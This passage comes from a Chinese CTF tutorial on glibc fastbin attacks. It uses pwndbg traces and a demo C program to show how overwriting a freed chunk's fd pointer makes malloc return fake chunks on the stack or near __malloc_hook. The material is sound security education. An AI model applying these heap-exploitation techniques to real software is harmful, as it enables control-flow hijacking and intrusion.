07:0038│     0x7fff8cde18b8 ◂— 0x355e8484b10ddc00
─────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────
 ► 0         0x40065f main+57
   1   0x7440b203a840 __libc_start_main+240
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> bin
fastbins
0x20: 0x20503000 ◂— 0x0
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg> x/8gx 0x20503000
0x20503000:     0x0000000000000000      0x0000000000000021
0x20503010:     0x0000000000000000      0x0000000000000000
0x20503020:     0x0000000000000000      0x0000000000020fe1
0x20503030:     0x0000000000000000      0x0000000000000000
pwndbg> n
32          malloc(0x10);
LEGEND: STACK | HEAP | CODE | DATA | RWX | RODATA
─────────────────────────────────[ REGISTERS / show-flags on / show-compact-regs off ]──────────────────────────────────
*RAX  0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
 RBX  0x0
 RCX  0x7440b23deb00 (__memalign_hook) —▸ 0x7440b209fea0 (memalign_hook_ini) ◂— push r12
*RDX  0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
 RDI  0xffffffff
 RSI  0x7440b23deb28 (main_arena+8) —▸ 0x20503000 ◂— 0x0
 R8   0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
 R9   0x0
 R10  0x8b8
 R11  0x7440b209e540 (free) ◂— push r13
 R12  0x400530 (_start) ◂— xor ebp, ebp
 R13  0x7fff8cde19a0 ◂— 0x1
 R14  0x0
 R15  0x0
 RBP  0x7fff8cde18c0 —▸ 0x400700 (__libc_csu_init) ◂— push r15
 RSP  0x7fff8cde1880 —▸ 0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
*RIP  0x40066a (main+68) ◂— mov edi, 0x10
 EFLAGS 0x202 [ cf pf af zf sf IF df of ]
──────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]──────────────────────────────────────────
   0x400657 <main+49>    mov    rdi, rax
   0x40065a <main+52>    call   free@plt                      <free@plt>

   0x40065f <main+57>    lea    rdx, [rbp - 0x30]
   0x400663 <main+61>    mov    rax, qword ptr [rbp - 0x40]
   0x400667 <main+65>    mov    qword ptr [rax], rdx
 ► 0x40066a <main+68>    mov    edi, 0x10
   0x40066f <main+73>    call   malloc@plt                      <malloc@plt>

   0x400674 <main+78>    mov    edi, 0x10
   0x400679 <main+83>    call   malloc@plt                      <malloc@plt>

   0x40067e <main+88>    mov    qword ptr [rbp - 0x38], rax
   0x400682 <main+92>    mov    rax, qword ptr [rbp - 0x38]
───────────────────────────────────────────────────[ SOURCE (CODE) ]────────────────────────────────────────────────────
In file: /home/ctf/CTF-Workspace/fastbin-attack/Alloc_to_Stack/example1.c
   27
   28     // 修改 fd 指针，指向栈上伪造的 chunk
   29     *(long long *)chunk1 = (long long)&stack_chunk;
   30
   31     // 第一次 malloc：从 fastbin 取出原来的 chunk1
 ► 32     malloc(0x10);
   33
   34     // 第二次 malloc：返回栈上的 stack_chunk 地址
   35     chunk_a = malloc(0x10);
   36
   37     // 打印结果验证
───────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────
00:0000│ rsp 0x7fff8cde1880 —▸ 0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
01:0008│     0x7fff8cde1888 —▸ 0x40074d (__libc_csu_init+77) ◂— add rbx, 1
02:0010│ rdx 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
03:0018│     0x7fff8cde1898 ◂— 0x21 /* '!' */
04:0020│     0x7fff8cde18a0 —▸ 0x400700 (__libc_csu_init) ◂— push r15
05:0028│     0x7fff8cde18a8 —▸ 0x400530 (_start) ◂— xor ebp, ebp
06:0030│     0x7fff8cde18b0 —▸ 0x7fff8cde19a0 ◂— 0x1
07:0038│     0x7fff8cde18b8 ◂— 0x355e8484b10ddc00
─────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────
 ► 0         0x40066a main+68
   1   0x7440b203a840 __libc_start_main+240
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> n
35          chunk_a = malloc(0x10);
LEGEND: STACK | HEAP | CODE | DATA | RWX | RODATA
─────────────────────────────────[ REGISTERS / show-flags on / show-compact-regs off ]──────────────────────────────────
 RAX  0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
 RBX  0x0
*RCX  0x7440b23deb20 (main_arena) ◂— 0x0
*RDX  0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
*RDI  0x0
*RSI  0x7440b23deb20 (main_arena) ◂— 0x0
*R8   0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
 R9   0x0
 R10  0x8b8
 R11  0x7440b209e540 (free) ◂— push r13
 R12  0x400530 (_start) ◂— xor ebp, ebp
 R13  0x7fff8cde19a0 ◂— 0x1
 R14  0x0
 R15  0x0
 RBP  0x7fff8cde18c0 —▸ 0x400700 (__libc_csu_init) ◂— push r15
 RSP  0x7fff8cde1880 —▸ 0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
*RIP  0x400674 (main+78) ◂— mov edi, 0x10
 EFLAGS 0x202 [ cf pf af zf sf IF df of ]
──────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]──────────────────────────────────────────
   0x40065f <main+57>    lea    rdx, [rbp - 0x30]
   0x400663 <main+61>    mov    rax, qword ptr [rbp - 0x40]
   0x400667 <main+65>    mov    qword ptr [rax], rdx
   0x40066a <main+68>    mov    edi, 0x10
   0x40066f <main+73>    call   malloc@plt                      <malloc@plt>

 ► 0x400674 <main+78>    mov    edi, 0x10
   0x400679 <main+83>    call   malloc@plt                      <malloc@plt>

   0x40067e <main+88>    mov    qword ptr [rbp - 0x38], rax
   0x400682 <main+92>    mov    rax, qword ptr [rbp - 0x38]
   0x400686 <main+96>    mov    rsi, rax
   0x400689 <main+99>    mov    edi, 0x400788
───────────────────────────────────────────────────[ SOURCE (CODE) ]────────────────────────────────────────────────────
In file: /home/ctf/CTF-Workspace/fastbin-attack/Alloc_to_Stack/example1.c
   30
   31     // 第一次 malloc：从 fastbin 取出原来的 chunk1
   32     malloc(0x10);
   33
   34     // 第二次 malloc：返回栈上的 stack_chunk 地址
 ► 35     chunk_a = malloc(0x10);
   36
   37     // 打印结果验证
   38     printf("chunk_a 返回的地址: %p\n", chunk_a);
   39     printf("stack_chunk 的地址: %p\n", &stack_chunk);
   40     printf("是否成功分配到栈上: %s\n",
───────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────
00:0000│ rsp 0x7fff8cde1880 —▸ 0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
01:0008│     0x7fff8cde1888 —▸ 0x40074d (__libc_csu_init+77) ◂— add rbx, 1
02:0010│ r8  0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
03:0018│     0x7fff8cde1898 ◂— 0x21 /* '!' */
04:0020│     0x7fff8cde18a0 —▸ 0x400700 (__libc_csu_init) ◂— push r15
05:0028│     0x7fff8cde18a8 —▸ 0x400530 (_start) ◂— xor ebp, ebp
06:0030│     0x7fff8cde18b0 —▸ 0x7fff8cde19a0 ◂— 0x1
07:0038│     0x7fff8cde18b8 ◂— 0x355e8484b10ddc00
─────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────
 ► 0         0x400674 main+78
   1   0x7440b203a840 __libc_start_main+240
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> x/8gx 0x20503000
0x20503000:     0x0000000000000000      0x0000000000000021 ← chunk 头（prev_size, size）
0x20503010:     0x00007fff8cde1890      0x0000000000000000  ← fd 指向栈上的 stack_chunk！
0x20503020:     0x0000000000000000      0x0000000000020fe1
0x20503030:     0x0000000000000000      0x0000000000000000
pwndbg> x/8gx 0x00007fff8cde1890
0x7fff8cde1890: 0x00007fff8cde18be      0x0000000000000021
0x7fff8cde18a0: 0x0000000000400700      0x0000000000400530
0x7fff8cde18b0: 0x00007fff8cde19a0      0x355e8484b10ddc00
0x7fff8cde18c0: 0x0000000000400700      0x00007440b203a840
pwndbg> p stack_chunk
$1 = {
  pre_size = 140735556753598,
  size = 33,
  fd = 4196096,
  bk = 4195632
}
pwndbg> p &stack_chunk
$2 = (CHUNK *) 0x7fff8cde1890
pwndbg>
```
成功把 chunk1 的 fd 指针指向了栈上伪造的 stack_chunk。

### 小总结
通过该技术我们可以把 fastbin chunk 分配到栈中，从而控制返回地址等关键数据。要实现这一点我们需要劫持 fastbin 中 chunk 的 fd 域，把它指到栈上，当然同时需要栈上存在有满足条件的 size 值。

## Arbitrary Alloc
Arbitrary Alloc 其实与 Alloc to stack 是完全相同的，唯一的区别是分配的目标不再是栈中。 事实上只要满足目标地址存在合法的 size 域（这个 size 域是构造的，还是自然存在的都无妨），我们可以把 chunk 分配到任意的可写内存中，比如 bss、heap、data、stack 等等。

### 不怎么深入但浅出
```c
#include <stdio.h>
#include <stdlib.h>

int main(void)
{
    void *chunk1;
    void *chunk_a;

    // 分配一个 fastbin chunk（0x60 数据区 + 0x10 头部 = 0x70）
    chunk1 = malloc(0x60);

    // 释放它，进入 fastbin
    free(chunk1);

    // 修改 fd 指针，指向 __malloc_hook 附近的地址（利用字节错位）
    // 0x7ffff7dd1af5 是 __malloc_hook 附近可以错位出 0x7f 大小的地方
    // -0x8 是为了让 fd 指向伪造 chunk 的起始位置
    *(long long *)chunk1 = 0x7ffff7dd1af5 - 0x8;

    // 第一次 malloc：从 fastbin 取出原来的 chunk1
    malloc(0x60);

    // 第二次 malloc：返回 __malloc_hook 附近的地址
    chunk_a = malloc(0x60);
    return 0;
}
```
在第13行下断点看一下b 13，在18行断一下b 18：
```shell
pwndbg> fastbin
fastbins
empty
```
最开始是empty因为 free(chunk1) 还没有执行，我们往下走：
```shell
pwndbg> fastbin
fastbins
0x70: 0x310cc000 ◂— 0x0
pwndbg> x/20gx 0x310cc000
0x310cc000:     0x0000000000000000      0x0000000000000071
0x310cc010:     0x0000000000000000      0x0000000000000000
0x310cc020:     0x0000000000000000      0x0000000000000000
0x310cc030:     0x0000000000000000      0x0000000000000000
0x310cc040:     0x0000000000000000      0x0000000000000000
0x310cc050:     0x0000000000000000      0x0000000000000000
0x310cc060:     0x0000000000000000      0x0000000000000000
0x310cc070:     0x0000000000000000      0x0000000000020f91
0x310cc080:     0x0000000000000000      0x0000000000000000
0x310cc090:     0x0000000000000000      0x0000000000000000
pwndbg>
```
两次单步进到修改fd指针的代码：
```shell
pwndgb> n
pwndbg> n
pwndbg> x/8gx chunk1
0x310cc010:     0x00007ffff7dd1aed      0x0000000000000000
0x310cc020:     0x0000000000000000      0x0000000000000000
0x310cc030:     0x0000000000000000      0x0000000000000000
0x310cc040:     0x0000000000000000      0x0000000000000000
```
看到 fd 字段（第二个 8 字节）被改成了 0x7ffff7dd1aed，虽然修改的是chunk1的内容，但是由于被修改的位置恰好是chunk1的fd位置，所以fastbin就误以为0x7ffff7dd1aed是在chunk1前释放的一个chunk。0x7ffff7dd1aed也就是我们常说的带有malloc_hook的fake_chunk，接下来是利用pwndbg自带的指令进行自动化查找：

首先看一下当前main_arena地址：
```shell
pwndbg> x/8gx chunk1
0x310cc010:     0x00007ffff7dd1aed      0x0000000000000000
0x310cc020:     0x0000000000000000      0x0000000000000000
0x310cc030:     0x0000000000000000      0x0000000000000000
0x310cc040:     0x0000000000000000      0x0000000000000000
pwndbg> print (void*)&main_arena
$1 = (void *) 0x6ffca26a7b20 <main_arena>
```
这里打印出了main_arena的地址：0x6ffca26a7b20，malloc_hook相对main_arena的偏移为0x10，这个是固定的：
```shell
pwndbg> x/4gx 0x6ffca26a7b20-0x10
0x6ffca26a7b10 <__malloc_hook>: 0x0000000000000000      0x0000000000000000
0x6ffca26a7b20 <main_arena>:    0x0000000000000000      0x0000000000000000
```
可以看到malloc_hook的地址为`0x6ffca26a7b10`，接下来：
```shell
pwndbg> find_fake_fast 0x6ffca26a7b10 0x70
Searching for fastbin size fields up to 0x70, starting at 0x6ffca26a7aa8 resulting in an overlap of 0x6ffca26a7b10
FAKE CHUNKS
Fake chunk | PREV_INUSE | IS_MMAPED | NON_MAIN_ARENA
Addr: 0x6ffca26a7aed
prev_size: 0xfca26a6260000000
size: 0x6f
fd: 0xfca2368ea0000000
bk: 0xfca2368a7000006f
fd_nextsize: 0x6f
bk_nextsize: 0x00
```
接下来的两次malloc，第一次会将fastbin中原有释放掉的chunk1重启，第二次malloc就会将带有malloc_hook的fake_chunk作为正常的chunk启用，并且将malloc指针赋给chunk_a。因为malloc_hook地址存在于chunk_a内容部分的地址，所以对chunk_a进行恶意写操作的话，也会写到malloc_hook中，从而控制hook流程。

## References

- CTF-Wiki
    - [Fastbin Attack](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/fastbin-attack/)

- Blogs
    - [HAPPYers - free总结](https://www.e-com-net.com/article/1706111896937115648.htm)
    - [weixin_44304686 - malloc.c源码阅读之__libc_free](https://www.e-com-net.com/article/1292670405001158656.htm)

- CSDN
    - [好好说话之Fastbin Attack（2）：House Of Spirit](https://blog.csdn.net/qq_41202237/article/details/109284167)
    - [好好说话之Fastbin Attack（4）：Arbitrary Alloc](https://blog.csdn.net/qq_41202237/article/details/112320919)

- 先知
    - [YOLO - 堆利用之House Of Spirit](https://xz.aliyun.com/news/14155)

- 知乎
    - [二进制安全之堆溢出（系列）—— house of spirit](https://zhuanlan.zhihu.com/p/78304033)
